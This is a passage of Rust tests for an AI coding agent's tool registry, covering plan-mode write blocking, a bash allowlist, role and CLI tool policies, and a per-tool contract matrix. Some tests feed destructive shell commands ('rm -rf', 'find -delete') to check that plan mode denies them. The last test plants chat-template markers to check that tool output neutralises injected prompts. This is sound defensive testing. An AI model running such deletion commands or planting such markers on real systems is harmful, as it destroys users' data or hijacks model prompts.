                "search_find" => serde_json::json!({"path": ".", "pattern": "*.rs"}),
                "search_glob" => serde_json::json!({"path": ".", "pattern": "**/*.rs"}),
                "git" => serde_json::json!({"subcommand": "status"}),
                // #168：`skill` 未接线时 fail-loud（非「未知工具」即证明分发已接）。
                "skill" => serde_json::json!({"id": "nope"}),
                "fs_patch" => {
                    serde_json::json!({"edits": [{"path": "t.txt", "old_text": "x", "new_text": "y"}]})
                }
                other => panic!("表新增了未覆盖的工具：{other}"),
            };
            if let Err(e) = execute(t.name, &args, &c) {
                assert!(
                    !e.message
                        .message(crate::i18n::Lang::Zh)
                        .contains("未知工具"),
                    "{} 未接分发：{e}",
                    t.name
                );
            }
        }
    }

    /// ADR-031 D1：bash_bg 工具面错误分支——空命令 / 审批拒绝 / registry 未配置。
    #[test]
    fn adr031_bash_bg_error_branches() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        // (1) 空命令 → InvalidParams。
        let c = ctx(&s, &gate, &cfg);
        let err = execute("bash_bg", &serde_json::json!({"command": "  "}), &c).unwrap_err();
        assert_eq!(err.code, ToolErrorCode::InvalidParams);
        // (2) 审批拒绝 → BashDenied。
        let deny = DenyBashGate;
        let c2 = ctx(&s, &deny, &cfg);
        let err = execute("bash_bg", &serde_json::json!({"command": "echo x"}), &c2).unwrap_err();
        assert_eq!(err.code, ToolErrorCode::BashDenied);
        // (3) bg_registry=None → BashFailed（"需要 BgTaskRegistry"）。
        let c3 = ctx(&s, &gate, &cfg);
        let err = execute("bash_bg", &serde_json::json!({"command": "echo x"}), &c3).unwrap_err();
        assert_eq!(err.code, ToolErrorCode::BashFailed);
        assert!(
            err.message
                .message(crate::i18n::Lang::Zh)
                .contains("BgTaskRegistry"),
            "提示 registry 未配置：{err}"
        );
    }

    /// #115 TC-AC1-2（负例）：一致性断言**非恒真**——未登记工具必报「未知」。
    #[test]
    fn t115_ac1_unknown_tool_is_unknown_not_vacuous() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let c = ctx(&s, &DenyBashGate, &cfg);
        let e = execute("no_such_tool_xyz", &serde_json::json!({}), &c).expect_err("未登记必拒");
        assert!(
            e.message
                .message(crate::i18n::Lang::Zh)
                .contains("未知工具"),
            "{e}"
        );
        assert_eq!(group_of("no_such_tool_xyz"), None);
    }

    /// #115 TC-AC2-1：组词表唯一真源——成员由表派生，`mcp` 为动态组。
    #[test]
    fn t115_ac2_group_table_is_single_source() {
        for g in TOOL_GROUP_NAMES {
            for name in tools_in_group(g) {
                assert_eq!(group_of(name), Some(*g), "{name} 组归属不一致");
            }
        }
        for t in TOOL_TABLE {
            assert!(
                tools_in_group(t.group).contains(&t.name),
                "{} 不在其组 {:?} 内",
                t.name,
                t.group
            );
        }
        // 动态组：native 表内无成员（成员由会话 MCP 池决定）。
        assert!(TOOL_GROUP_NAMES.contains(&"mcp"));
        assert!(tools_in_group("mcp").is_empty());
        assert_eq!(group_of("mcp_anything_echo"), Some("mcp"));
    }

    /// ADR-043 #185 AC-1：plan 模式执行面围栏——写组 fail-loud `ModeBlocked`，
    /// 只读组放行；normal 模式（缺省）行为逐字节不变。
    #[test]
    fn adr043_plan_mode_blocks_write_groups_at_execute() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        fn plan<'a>(c: ToolContext<'a>) -> ToolContext<'a> {
            c.with_mode(crate::session::model::SessionMode::Plan)
        }
        // 写组：fs 写面（ADR-044 后 bash 不再整组禁——走白名单判定，见 ADR-044 测试）。
        let c2 = plan(ctx(&s, &gate, &cfg));
        let e2 = execute(
            "fs_write",
            &serde_json::json!({"path": "a.txt", "content": "x"}),
            &c2,
        )
        .unwrap_err();
        assert!(
            e2.message
                .message(crate::i18n::Lang::Zh)
                .contains("plan 模式禁用"),
            "fs 写面也拦：{e2}"
        );
        // 只读组放行：search_grep（正常执行，非 ModeBlocked）。
        let c3 = plan(ctx(&s, &gate, &cfg));
        let r3 = execute(
            "search_grep",
            &serde_json::json!({"path": ".", "pattern": "zzz_no_such"}),
            &c3,
        );
        assert!(r3.is_ok(), "只读组放行：{r3:?}");
        // normal 缺省：同样调用不经围栏（fs_write 真写成功）。
        let c4 = ctx(&s, &gate, &cfg);
        let r4 = execute(
            "fs_write",
            &serde_json::json!({"path": "a.txt", "content": "x"}),
            &c4,
        );
        assert!(r4.is_ok(), "normal 缺省不受围栏影响：{r4:?}");
        // en 文案键（T4-E 同款双语面）——ADR-044 后 bash 走白名单判定，
        // en 面改用 fs_write（仍整组禁）验证 ModeBlocked 键。
        let c5 = plan(ctx(&s, &gate, &cfg));
        let e5 = execute(
            "fs_write",
            &serde_json::json!({"path": "a.txt", "content": "x"}),
            &c5,
        )
        .unwrap_err();
        assert!(
            e5.message
                .message(crate::i18n::Lang::En)
                .contains("plan mode"),
            "en 面：{e5}"
        );
    }

    /// ADR-044 M2-B：plan 模式 bash 白名单三面接线——
    /// 执行面（层一只读放行 / 层一写类拒 / 层二 flag 拒）+ 请求面（bash 保留在可用集）。
    #[test]
    fn adr044_plan_mode_bash_allowlist_wiring() {
        use crate::session::model::SessionMode;
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        fn plan<'a>(c: ToolContext<'a>) -> ToolContext<'a> {
            c.with_mode(SessionMode::Plan)
        }
        // 执行面：只读放行（正常执行非 ModeBlocked）。
        let c = plan(ctx(&s, &gate, &cfg));
        let r = execute("bash", &serde_json::json!({"command": "echo ok"}), &c);
        assert!(r.is_ok(), "plan 下白名单只读命令应放行：{r:?}");
        // 执行面：层一写类拒（TeMsg76，denial=write_class）。
        let c1 = plan(ctx(&s, &gate, &cfg));
        let e1 = execute("bash", &serde_json::json!({"command": "rm -rf x"}), &c1).unwrap_err();
        assert_eq!(e1.code, ToolErrorCode::ToolNotAllowed);
        assert!(
            e1.message
                .message(crate::i18n::Lang::Zh)
                .contains("白名单拒绝"),
            "层一拒文案：{e1}"
        );
        // 执行面：层二 flag 级写面拒（denial=flag_level）。
        let c2 = plan(ctx(&s, &gate, &cfg));
        let e2 = execute(
            "bash",
            &serde_json::json!({"command": "find . -name x -delete"}),
            &c2,
        )
        .unwrap_err();
        assert!(
            e2.message
                .message(crate::i18n::Lang::Zh)
                .contains("白名单拒绝"),
            "层二拒文案：{e2}"
        );
        // 请求面：bash 本体保留在 plan 可用集（模型可见可调，写命令执行面拒）。
        let p = SessionMode::Plan;
        let active_plan = active_tool_defs(tool_defs(), &net_tools::NET_OFF, None, Some(&p));
        assert!(
            active_plan.iter().any(|d| d.name == "bash"),
            "plan 可用集应保留 bash（ADR-044 白名单口径）"
        );
        assert!(
            !active_plan.iter().any(|d| d.name == "fs_write"),
            "fs 写面仍裁出 plan 可用集"
        );
    }

    /// ADR-043 #185 AC-2：请求面同源裁减——plan 模式下非只读组不进可用集；
    /// normal（None/Normal）可用集不变。
    #[test]
    fn adr043_plan_mode_filters_active_tool_defs() {
        use crate::session::model::SessionMode;
        let plan = SessionMode::Plan;
        let active_plan = active_tool_defs(tool_defs(), &net_tools::NET_OFF, None, Some(&plan));
        for d in &active_plan {
            let g = group_of(&d.name).expect("native 工具必有组");
            // ADR-044：bash 白名单例外——本体保留，写命令由执行面拒。
            if d.name == "bash" {
                continue;
            }
            assert!(
                is_readonly_group(g),
                "plan 可用集混入写组工具：{}（组 {g}）",
                d.name
            );
        }
        assert!(
            active_plan.iter().any(|d| d.name == "search_grep"),
            "只读组在 plan 可用集内"
        );
        // None（未接线）与 Normal：全量可用（既有行为不变；基线 = net 过滤后集合）。
        let normal = SessionMode::Normal;
        let a_none = active_tool_defs(tool_defs(), &net_tools::NET_OFF, None, None);
        let a_normal = active_tool_defs(tool_defs(), &net_tools::NET_OFF, None, Some(&normal));
        let a_baseline = active_tool_defs(tool_defs(), &net_tools::NET_OFF, None, None);
        assert_eq!(a_none, a_baseline);
        assert_eq!(a_normal, a_baseline);
    }

    /// #115 TC-AC4-1：可用集——net 禁用过滤 + 角色策略（deny 优先）。
    #[test]
    fn t115_ac4_active_set_and_deny_precedence() {
        let all = tool_defs();
        // net 禁用（NET_OFF）：fetch/web 不注册，其余在。
        let active = active_tool_defs(all.clone(), &net_tools::NET_OFF, None, None);
        assert!(!active.iter().any(|d| d.name == "fetch" || d.name == "web"));
        assert!(active.iter().any(|d| d.name == "fs_read"));
        // 角色白名单：仅 fs 组。
        let policy = RolePolicy {
            allow: ["fs".to_string()].into_iter().collect(),
            deny: Default::default(),
            ..Default::default()
        };
        assert!(policy.allows("fs_read"));
        assert!(!policy.allows("bash"));
        let active = active_tool_defs(all.clone(), &net_tools::NET_OFF, Some(&policy), None);
        assert!(active.iter().all(|d| d.name.starts_with("fs_")), "仅 fs");
        // deny 优先：allow net 但 deny net ⇒ net 不可用。
        let p2 = RolePolicy {
            allow: ["net".to_string(), "fs".to_string()].into_iter().collect(),
            deny: ["net".to_string()].into_iter().collect(),
            ..Default::default()
        };
        assert!(!p2.allows("fetch") && !p2.allows("web"), "deny 必优先");
        let net_on = net_tools::NetConfig {
            enabled: true,
            ..Default::default()
        };
        let active = active_tool_defs(all, &net_on, Some(&p2), None);
        assert!(!active.iter().any(|d| d.name == "fetch" || d.name == "web"));
        assert!(active.iter().any(|d| d.name == "fs_read"));
    }

    /// **#124 CLI-6**：`-t/-xt/-nt/-nbt` 语义 —— 判定顺序（`-xt` 最后生效）、名字/组两面、交集。
    #[test]
    fn t124_cli6_tool_selection_semantics() {
        fn sel(tools: Option<&[&str]>, exclude: &[&str], nt: bool, nbt: bool) -> CliToolSelection {
            CliToolSelection {
                tools: tools.map(|v| v.iter().map(|s| (*s).to_string()).collect()),
                exclude: exclude.iter().map(|s| (*s).to_string()).collect(),
                no_tools: nt,
                no_builtin: nbt,
            }
        }
        let merge = |t: Option<&[&str]>, e: &[&str], nt: bool, nbt: bool| {
            merge_cli_selection(None, &sel(t, e, nt, nbt)).expect("有选择 ⇒ 必出策略")
        };
        // ① `-t` = 名字白名单（**替换**缺省选择，非追加）
        let p = merge(Some(&["fs_read"]), &[], false, false);
        assert!(p.allows("fs_read"));
        assert!(!p.allows("fs_write"), "`-t` 是替换，不是追加");
        // ② `-xt` **最后生效**：压过 `-t` 白名单
        let p = merge(Some(&["fs_read"]), &["fs_read"], false, false);
        assert!(!p.allows("fs_read"), "`-xt` 必须压过 `-t`");
        // ③ `-nt` 全禁（含 MCP 动态工具）
        let p = merge(None, &[], true, false);
        assert!(!p.allows("fs_read") && !p.allows("mcp_anything"));
        // ④ `-nbt` 禁内置、**保留 MCP 动态工具**（pi 同口径）
        let p = merge(None, &[], false, true);
        assert!(!p.allows("bash") && !p.allows("fs_read"));
        assert!(p.allows("mcp_anything"), "MCP 属外部工具，`-nbt` 不动它");
        // ⑤ **交集**：角色策略放行的组 ∩ CLI 名字白名单
        let role = RolePolicy {
            allow: ["fs".to_string()].into_iter().collect(),
            deny: Default::default(),
            ..Default::default()
        };
        let p = merge_cli_selection(
            Some(&role),
            &sel(Some(&["fs_read", "bash"]), &[], false, false),
        )
        .expect("合并");
        assert!(p.allows("fs_read"), "两边都放行");
        assert!(!p.allows("bash"), "CLI 放行但角色不放行 ⇒ 拒（交集）");
        assert!(!p.allows("fs_write"), "角色放行但 CLI 未列 ⇒ 拒（交集）");
        // ⑥ 全缺省 ⇒ `None`（零行为变化）；只有角色 ⇒ 原样透传
        assert!(merge_cli_selection(None, &CliToolSelection::default()).is_none());
        let p = merge_cli_selection(Some(&role), &CliToolSelection::default()).expect("有角色");
        assert!(p.allows("fs_read") && !p.allows("bash"));
        // ⑦ 名字校验（未知名字必须能被解析期挡下）
        assert!(cli_name_known("fs_read") && cli_name_known("mcp_anything"));
        assert!(!cli_name_known("no_such_tool_xyz") && !cli_name_known("fs"));
        // ⑨ 无组归属的名字：**角色面**不拦截（组语义），但 **CLI 面**照拦（名字面）
        assert!(
            RolePolicy::default().allows("no_such_tool_xyz"),
            "无组归属：角色面不拦截"
        );
        assert!(!merge(Some(&["read"]), &[], false, false).allows("no_such_tool_xyz"));
        assert!(!merge(None, &[], false, true).allows("no_such_tool_xyz"));
        // ⑩ 执行层纵深：CLI 排除同样 fail-closed（即使请求过滤被绕过）
        let (_d, sb) = fixture();
        let gate = AllowAllGate;
        let cfg = BashConfig::default();
        let sel_policy = merge(None, &["bash"], false, false);
        let c = ctx(&sb, &gate, &cfg).with_role_policy(Some(&sel_policy));
        let e = execute("bash", &serde_json::json!({"command": "echo hi"}), &c)
            .expect_err("被 -xt 排除的工具必拒");
        assert_eq!(e.code, ToolErrorCode::ToolNotAllowed);

        // ⑧ 单一判定点：可用集（prompt 段与 request.tools 同源）随之收缩
        let active = active_tool_defs(tool_defs(), &net_tools::NET_OFF, Some(&p), None);
        assert!(
            active.iter().all(|d| d.name.starts_with("fs_")),
            "可用集须与判定点一致：{:?}",
            active.iter().map(|d| d.name.clone()).collect::<Vec<_>>()
        );
    }

    /// #118 TC-AC2-1：执行层纵深拒绝——角色未授权 ⇒ `ToolNotAllowed`
    /// （即使请求过滤被绕过也 fail-closed）；已授权工具照常。
    #[test]
    fn t118_ac2_execution_guard_denies_unallowed() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        let policy = RolePolicy {
            allow: ["fs".to_string()].into_iter().collect(),
            deny: Default::default(),
            ..Default::default()
        };
        let c = ctx(&s, &gate, &cfg).with_role_policy(Some(&policy));
        let e = execute("bash", &serde_json::json!({"command": "echo hi"}), &c)
            .expect_err("未授权必拒");
        assert_eq!(e.code, ToolErrorCode::ToolNotAllowed);
        assert!(
            e.message
                .message(crate::i18n::Lang::Zh)
                .contains("角色未授权"),
            "{e}"
        );
        // 已授权工具不受影响。
        let out = execute(
            "fs_write",
            &serde_json::json!({"path": "a.txt", "content": "x"}),
            &c,
        )
        .expect("已授权工具应可执行");
        assert!(out.text.contains("已写入"), "{out}");
        // 无策略 ⇒ 全允许（既有行为不变）。
        let c0 = ctx(&s, &gate, &cfg);
        assert!(execute("bash", &serde_json::json!({"command": "true"}), &c0).is_ok());
    }

    /// #131 AC-1：**经表分发**的 `fs_read` 读图 ⇒ 富结果（覆盖 `exec_rich` 分流臂）；
    /// 纯文本仍走 `exec_rich: None` 臂且**逐字节不变**。
    #[test]
    fn t131_registry_fs_read_rich_dispatch() {
        let (d, sb) = fixture();
        let gate = AllowAllGate;
        let cfg = BashConfig::default();
        let ctx = ToolContext::new(&sb, &gate, &cfg, &net_tools::NET_OFF);

        let img =
            image::RgbImage::from_fn(3, 2, |x, y| image::Rgb([(x * 50) as u8, (y * 80) as u8, 7]));
        let mut buf = std::io::Cursor::new(Vec::new());
        image::DynamicImage::ImageRgb8(img)
            .write_to(&mut buf, image::ImageFormat::Png)
            .expect("编码测试图");
        std::fs::write(d.path().join("s.png"), buf.into_inner()).expect("写图");

        let out = execute("fs_read", &serde_json::json!({"path": "s.png"}), &ctx).expect("读图");
        assert!(out.has_blocks(), "经表分发也须出块：{out:?}");
        assert!(
            out.text.contains("图像 image/png 3×2"),
            "文本投影须可读：{}",
            out.text
        );

        std::fs::write(d.path().join("m.txt"), "abc").expect("写文本");
        let t = execute("fs_read", &serde_json::json!({"path": "m.txt"}), &ctx).expect("读文本");
        assert!(!t.has_blocks(), "文本不得带块");
        assert_eq!(t.text, "abc");
    }

    /// #169 T5-E / AC-7：**派发层**语种接线——`ctx.lang` 必须真实生效到工具载荷。
    /// 缺省 `Zh`（不接线）= 迁移前行为逐字节一致；`with_lang(En)` ⇒ en 面且零 CJK。
    /// （T5-D 已穷举「键取词面」，本用例钉的是此前缺失的「派发 → 注入」半环。）
    #[test]
    fn t5e_dispatch_follows_ctx_lang() {
        let (d, sb) = fixture();
        let gate = AllowAllGate;
        let cfg = BashConfig::default();
        let zh_ctx = ToolContext::new(&sb, &gate, &cfg, &net_tools::NET_OFF);
        let en = zh_ctx.with_lang(crate::i18n::Lang::En);
        let zh = ToolContext::new(&sb, &gate, &cfg, &net_tools::NET_OFF);
        let cjk = |s: &str| s.chars().any(|c| ('\u{4E00}'..='\u{9FFF}').contains(&c));

        // fs_read 全文截断面：fs_tools 内层 256KB 尾注 + 派发层 cap 256KB 统一尾注
        // （双层防线，可见尾部 = cap 面）——两层都经 ctx.lang 取词。
        std::fs::write(d.path().join("big.txt"), vec![b'x'; 256 * 1024 + 8]).expect("写大文件");
        let z = execute("fs_read", &serde_json::json!({"path": "big.txt"}), &zh).expect("读");
        let e = execute("fs_read", &serde_json::json!({"path": "big.txt"}), &en).expect("读");
        assert!(
            z.text.contains("统一截断"),
            "zh cap 面：{}",
            &z.text[z.text.len() - 80..]
        );
        assert!(
            e.text.contains("tool output truncated uniformly"),
            "en cap 面：{}",
            &e.text[e.text.len() - 100..]
        );
        assert!(!cjk(&e.text), "en 面零 CJK");
        assert_ne!(z.text, e.text, "语种确实生效（非恒 zh）");

        // fs_read 定位读越界 ⇒ FsReadOffsetOob（纯表键 Ok 载荷）。
        std::fs::write(d.path().join("t.txt"), "a\nb\n").expect("写");
        let e2 = execute(
            "fs_read",
            &serde_json::json!({"path": "t.txt", "offset": 9}),
            &en,
        )
        .expect("越界返回诚实空面");
        assert!(
            e2.text.contains("0..=") && !cjk(&e2.text),
            "en：{}",
            e2.text
        );

        // git 未知开关 ⇒ 错误面是**结构化 kind**（消费端按语种渲染，不经派发层取词）；
        // 此处断言 en 面可取且与 zh 异（kind 渲染断言，非派发断言）。
        // git 的派发注入面是其 Ok 载荷（truncate / 空输出，见 execute_with）。
        let e3 = execute(
            "git",
            &serde_json::json!({"subcommand": "branch", "args": ["--unknown"]}),
            &en,
        )
        .expect_err("未知开关必拒");
        let en_face = e3.message.message(crate::i18n::Lang::En);
        assert!(
            en_face.contains("does not allow flag") && !cjk(&en_face),
            "en 面：{en_face}"
        );
        assert_ne!(en_face, e3.message.message(crate::i18n::Lang::Zh));

        // fs_list 空目录 ⇒ FsListEmpty en 面。
        std::fs::create_dir(d.path().join("emptydir")).expect("建目录");
        let e4 = execute("fs_list", &serde_json::json!({"path": "emptydir"}), &en).expect("列目录");
        assert!(
            e4.text.contains("empty directory") && !cjk(&e4.text),
            "en：{}",
            e4.text
        );
    }

    /// #131 T3.3 / AC-11：`ToolContext.image_auto_resize` **真正**决定缩不缩。
    #[test]
    fn t131_ctx_image_auto_resize_switch_is_honored() {
        let (d, sb) = fixture();
        let gate = AllowAllGate;
        let cfg = BashConfig::default();
        // 2001×4 ⇒ 越过 2000 触发阈值（宽度超）。
        let img = image::RgbImage::from_fn(2001, 4, |x, y| {
            image::Rgb([(x % 256) as u8, (y * 10) as u8, 3])
        });
        let mut buf = std::io::Cursor::new(Vec::new());
        image::DynamicImage::ImageRgb8(img)
            .write_to(&mut buf, image::ImageFormat::Png)
            .expect("编码测试图");
        std::fs::write(d.path().join("wide.png"), buf.into_inner()).expect("写图");

        let on =
            ToolContext::new(&sb, &gate, &cfg, &net_tools::NET_OFF).with_image_auto_resize(true);
        let a = execute("fs_read", &serde_json::json!({"path": "wide.png"}), &on).expect("读");
        assert!(a.text.contains("已降采样"), "开 ⇒ 必须缩：{}", a.text);

        let off =
            ToolContext::new(&sb, &gate, &cfg, &net_tools::NET_OFF).with_image_auto_resize(false);
        let b = execute("fs_read", &serde_json::json!({"path": "wide.png"}), &off).expect("读");
        assert!(!b.text.contains("已降采样"), "关 ⇒ 不得缩：{}", b.text);
        assert!(b.has_blocks(), "不缩也仍须带块");
        assert!(b.text.contains("2001×4"), "须报真实尺寸：{}", b.text);
    }

    // ────────────────────────────────────────────────────────────────
    // #170 M5：工具契约矩阵（TC-M5-1 / TC-M5-2）
    //
    // TOOL_TABLE 是唯一真源（表驱动）：矩阵按 tool_names() 逐行核对——
    // **新注册工具而矩阵无行 ⇒ TC-M5-1 红**（AC-8 机械判据）；
    // TC-M5-2 用合成名注入证明「缺行检测」真实有判别力（防恒真）。
    // ────────────────────────────────────────────────────────────────

    /// 合法参数的期望：Ok（到达工具体并成功）或特定业务 fail-closed kind
    /// （到达工具体、按契约失败——如 NET_OFF ⇒ NetDisabled、非 repo ⇒ GitNotRepo）。
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    enum M5Legal {
        Ok,
        NetDisabled,
        GitNotRepo,
    }

    /// 非法参数的期望 kind（均为 `InvalidParams` 码；kind 精确匹配）。
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    enum M5Invalid {
        ParamsInvalid,
        SkillIdMissing,
    }

    /// 契约矩阵行：每工具一行——合法参数须到达工具体，非法参数须解析层拦截。
    struct M5Row {
        tool: &'static str,
        /// 惰性构造（`serde_json::Value` 非常量可构造，`static` 行装不下）。
        legal: fn() -> serde_json::Value,
        legal_expect: M5Legal,
        legal_contains: &'static str,
        invalid: fn() -> serde_json::Value,
        invalid_expect: M5Invalid,
    }

    fn m5_j(v: serde_json::Value) -> serde_json::Value {
        v
    }

    const M5_ROWS: &[M5Row] = &[
        M5Row {
            tool: "bash",
            legal: || m5_j(serde_json::json!({"command": "echo m5-probe-bash"})),
            legal_expect: M5Legal::Ok,
            legal_contains: "m5-probe-bash",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "bash_bg",
            legal: || m5_j(serde_json::json!({"command": "echo m5-probe-bg"})),
            legal_expect: M5Legal::Ok,
            // ADR-031 D1：注册即返回 task_id（输出**下一轮**注入，非同步回传）。
            legal_contains: "bg-",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "fetch",
            legal: || m5_j(serde_json::json!({"url": "https://example.invalid/m5"})),
            legal_expect: M5Legal::NetDisabled,
            legal_contains: "",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "fs_edit",
            legal: || {
                m5_j(serde_json::json!({"path": "e.txt", "old_text": "alpha", "new_text": "beta"}))
            },
            legal_expect: M5Legal::Ok,
            legal_contains: "",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "fs_list",
            legal: || m5_j(serde_json::json!({"path": "."})),
            legal_expect: M5Legal::Ok,
            legal_contains: "x",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "fs_patch",
            legal: || {
                m5_j(
                    serde_json::json!({"edits": [{"path": "e.txt", "old_text": "beta", "new_text": "gamma"}]}),
                )
            },
            legal_expect: M5Legal::Ok,
            legal_contains: "",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "fs_read",
            legal: || m5_j(serde_json::json!({"path": "x/y.txt"})),
            legal_expect: M5Legal::Ok,
            legal_contains: "m5-dispatch-probe",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "fs_write",
            legal: || m5_j(serde_json::json!({"path": "w.txt", "content": "m5-write"})),
            legal_expect: M5Legal::Ok,
            legal_contains: "",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "git",
            legal: || m5_j(serde_json::json!({"subcommand": "status"})),
            legal_expect: M5Legal::GitNotRepo,
            legal_contains: "",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "search_find",
            legal: || m5_j(serde_json::json!({"path": ".", "pattern": "*.txt"})),
            legal_expect: M5Legal::Ok,
            legal_contains: "y.txt",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "search_glob",
            legal: || m5_j(serde_json::json!({"path": ".", "pattern": "**/*.txt"})),
            legal_expect: M5Legal::Ok,
            legal_contains: "y.txt",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "search_grep",
            legal: || m5_j(serde_json::json!({"path": ".", "pattern": "m5-dispatch-probe"})),
            legal_expect: M5Legal::Ok,
            legal_contains: "y.txt",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
        M5Row {
            tool: "skill",
            legal: || m5_j(serde_json::json!({"id": "socratic-plan"})),
            legal_expect: M5Legal::Ok,
            legal_contains: "socratic-plan",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::SkillIdMissing,
        },
        M5Row {
            tool: "web",
            legal: || m5_j(serde_json::json!({"query": "m5 probe"})),
            legal_expect: M5Legal::NetDisabled,
            legal_contains: "",
            invalid: || m5_j(serde_json::json!({})),
            invalid_expect: M5Invalid::ParamsInvalid,
        },
    ];

    /// 缺行检测（TC-M5-1 在真源上断言为空；TC-M5-2 注入合成名断言可捕获）。
    fn m5_missing_contracts<'a>(names: &[&'a str]) -> Vec<&'a str> {
        names
            .iter()
            .filter(|n| !M5_ROWS.iter().any(|r| r.tool == **n))
            .copied()
            .collect()
    }

    fn m5_check_legal(
        expect: M5Legal,
        out: Option<&ToolOutput>,
        err: Option<&ToolError>,
        tool: &str,
    ) {
        match expect {
            M5Legal::Ok => {
                let o = out.unwrap_or_else(|| panic!("{tool}: 合法参数必须成功，实得 {err:?}"));
                assert!(!o.text.is_empty(), "{tool}: Ok 但 text 空");
            }
            M5Legal::NetDisabled => {
                let e = err.unwrap_or_else(|| panic!("{tool}: 期望 NetDisabled，实得成功"));
                assert!(
                    matches!(e.message, ToolErrorKind::NetDisabled),
                    "{tool}: 期望 NetDisabled，实得 {e:?}"
                );
            }
            M5Legal::GitNotRepo => {
                let e = err.unwrap_or_else(|| panic!("{tool}: 期望 GitNotRepo，实得成功"));
                assert!(
                    matches!(e.message, ToolErrorKind::GitNotRepo { .. }),
                    "{tool}: 期望 GitNotRepo，实得 {e:?}"
                );
            }
        }
    }

    fn m5_check_invalid(expect: M5Invalid, err: &ToolError, tool: &str) {
        let ok = match expect {
            M5Invalid::ParamsInvalid => {
                matches!(err.message, ToolErrorKind::ParamsInvalid { .. })
                    && err.code == ToolErrorCode::InvalidParams
            }
            M5Invalid::SkillIdMissing => {
                matches!(err.message, ToolErrorKind::SkillIdMissing)
                    && err.code == ToolErrorCode::InvalidParams
            }
        };
        assert!(ok, "{tool}: 非法参数期望 {expect:?}，实得 {err:?}");
    }

    /// TC-M5-1（AC-8）：每个注册工具都有契约行，且合法/非法两格实证达标。
    #[test]
    fn t_m5_contract_matrix_complete() {
        // 前置：命中文件（fs_read/grep/find/glob 的靶）+ fs_edit/patch 的靶。
        let (d, s) = fixture();
        std::fs::create_dir_all(d.path().join("x")).expect("mkdir");
        std::fs::write(d.path().join("x/y.txt"), "m5-dispatch-probe\n").expect("写靶文件");
        std::fs::write(d.path().join("e.txt"), "alpha\n").expect("写编辑靶");
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        let bg = crate::agent::bg_registry::BgTaskRegistry::new(
            {
                let p = d.path().join("bg");
                std::fs::create_dir_all(&p).expect("mkdir bg output");
                p
            },
            d.path().to_path_buf(), // spawn_shell 的 cwd，必须已存在
        );
        let skill = crate::prompt::Skill::from_content(
            "socratic-plan",
            crate::prompt::SkillSource::Official,
            std::path::PathBuf::from("skills/official/socratic-plan/SKILL.md"),
            "---\nname: socratic-plan\ndescription: M5 契约探针\n---\n正文内容\n",
        );
        let skills = [skill];
        let c = ctx(&s, &gate, &cfg)
            .with_bg_registry(Some(&bg))
            .with_skills(Some(&skills));

        // 判据一：注册表真源逐行核对——缺行即红（新工具未登记 ⇒ 此处断言红）。
        let names = tool_names();
        let missing = m5_missing_contracts(&names);
        assert!(
            missing.is_empty(),
            "注册工具缺契约行（新工具注册后必须补 M5_ROWS）：{missing:?}"
        );

        // 判据二：每行合法/非法两格实证。
        for row in M5_ROWS {
            let legal = (row.legal)();
            let out = execute(row.tool, &legal, &c);
            match out {
                Ok(ref o) => m5_check_legal(row.legal_expect, Some(o), None, row.tool),
                Err(ref e) => {
                    // 合法参数不得被解析层弹回（fail-closed 须是业务 kind）。
                    assert!(
                        !matches!(e.message, ToolErrorKind::ParamsInvalid { .. }),
                        "{}: 合法参数被解析层弹回（契约形状过期）：{e:?}",
                        row.tool
                    );
                    if row.legal_expect == M5Legal::Ok {
                        panic!("{}: 合法参数须成功，实得 {e:?}", row.tool);
                    }
                    m5_check_legal(row.legal_expect, None, Some(e), row.tool);
                }
            }
            if let Ok(o) = &out {
                assert!(
                    o.text.contains(row.legal_contains),
                    "{}: Ok 但缺探针标记 {:?}：{}",
                    row.tool,
                    row.legal_contains,
                    o.text
                );
            }
            let invalid = (row.invalid)();
            let err = execute(row.tool, &invalid, &c)
                .err()
                .unwrap_or_else(|| panic!("{}: 非法参数 {} 须被拒", row.tool, invalid));
            m5_check_invalid(row.invalid_expect, &err, row.tool);
        }
    }

    /// S8 / ADR-097（AC1–AC4 端到端）：真实工具执行 ⇒ registry 出口已中和。
    ///
    /// 三条路径一次跑通：`.md` 走 `fs_read` ⇒ 逐字节不变（豁免）；`.py` ⇒ 换形 + 尾注；
    /// `bash` 的 `echo` ⇒ 换形 + 尾注（即使内容来自 `.md`）。
    #[test]
    fn s8_registry_exit_neutralizes_markers_end_to_end() {
        use crate::i18n::Lang;
        let (d, s) = fixture();
        let gate = AllowAllGate;
        let cfg = BashConfig::default();
        std::fs::write(
            d.path().join("plan.md"),
            "计划：聊天模板标记 <|im_start|> 出现在文档里",
        )
        .expect("写 md");
        std::fs::write(d.path().join("tool.py"), "x = '<|system|>'").expect("写 py");
